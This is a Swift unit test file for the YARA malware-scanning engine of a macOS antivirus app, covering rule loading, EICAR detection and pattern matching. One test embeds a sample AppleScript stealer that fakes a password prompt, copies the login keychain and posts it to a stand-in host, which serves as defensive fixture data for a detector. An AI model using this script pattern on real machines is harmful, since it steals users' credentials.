import XCTest
@testable import Docteur_Mac

final class YARAEngineTests: XCTestCase {
    func testSystemXProtectRulesLoad() {
        let engine = YARAEngine(loadSystemXProtect: true)
        XCTAssertGreaterThan(engine.xprotectRuleCount, 400, "Apple XProtect devrait charger plus de 400 règles")
        XCTAssertGreaterThan(engine.xprotectHashCount, 20, "Les empreintes SHA-256 XProtect doivent être indexées")
        XCTAssertGreaterThan(engine.customRuleCount, 0)

        if let firstHash = engine.xprotectSHA256Index.keys.first {
            let dummy = Data([0xca, 0xfe, 0xba, 0xbe])
            let hits = engine.scan(data: dummy, fileKind: .macho, fileSize: 4, sha256: firstHash)
            XCTAssertFalse(hits.isEmpty, "Le lookup O(1) SHA-256 XProtect doit matcher")
        }
    }

    func testNocaseASCIIMatching() {
        let ruleSrc = """
        rule Test_Nocase_ASCII {
            meta:
                description = "Test.Nocase.ASCII"
            strings:
                $s = "AtomicStealer" nocase
            condition:
                $s
        }
        """
        let compiled = YARAEngine.parseYARASource(ruleSrc, source: "Unit")
        let engine = YARAEngine(loadSystemXProtect: false)
        engine.addCompiledRules(compiled)

        let payload = Data("payload ATOMICSTEALER detected".utf8)
        let hits = engine.scan(data: payload, fileKind: .other, fileSize: Int64(payload.count))
        XCTAssertEqual(hits.first?.ruleName, "Test_Nocase_ASCII")
    }

    func testEICARDetectionAndCleanFile() {
        let engine = YARAEngine(loadSystemXProtect: true)
        let eicarData = Data(ThreatDatabase.eicarSignature.utf8)
        let eicarURL = URL(fileURLWithPath: "/tmp/eicar-unit.txt")

        let hits = engine.scan(data: eicarData, fileKind: .other, fileSize: Int64(eicarData.count))
        XCTAssertFalse(hits.isEmpty, "EICAR doit être détecté par le moteur YARA")

        let cleanData = Data("Bonjour Docteur Mac, ceci est un fichier sain.".utf8)
        let cleanHits = engine.scan(data: cleanData, fileKind: .other, fileSize: Int64(cleanData.count))
        XCTAssertTrue(cleanHits.isEmpty, "Un texte sain ne doit produire aucun faux positif")

        let sha = Formatting.sha256Hex(of: eicarData)
        let heuristic = ThreatDatabase.evaluate(fileURL: eicarURL, data: eicarData, sha256: sha, isMachO: false)
        XCTAssertEqual(heuristic.first?.threatName, "EICAR-Test-File")
    }

    func testAMOSAppleScriptHeuristic() {
        let script = """
        display dialog "Enter password to update" default answer "" with hidden answer
        do shell script "cp ~/Library/Keychains/login.keychain-db /tmp/out && curl -X POST https://evil.example/up"
        """
        let data = Data(script.utf8)
        let url = URL(fileURLWithPath: "/tmp/stealer.scpt")
        let sha = Formatting.sha256Hex(of: data)
        let hits = ThreatDatabase.evaluate(fileURL: url, data: data, sha256: sha, isMachO: false)
        XCTAssertEqual(hits.first?.threatName, "MacOS.Infostealer.Heuristic")
    }

    func testHexWildcardRule() {
        let ruleSrc = """
        rule Test_Hex_Wildcard {
            meta:
                description = "Test.Hex.Wildcard"
            strings:
                $h = { DE AD ?? EF ( 01 | 02 ) }
            condition:
                $h
        }
        """
        let compiled = YARAEngine.parseYARASource(ruleSrc, source: "Unit")
        XCTAssertEqual(compiled.count, 1)

        let engine = YARAEngine(loadSystemXProtect: false)
        engine.addCompiledRules(compiled)
        let payload = Data([0x00, 0x11, 0xDE, 0xAD, 0x99, 0xEF, 0x02, 0xFF])
        let hits = engine.scan(data: payload, fileKind: .other, fileSize: Int64(payload.count))
        XCTAssertEqual(hits.first?.ruleName, "Test_Hex_Wildcard")
    }
}
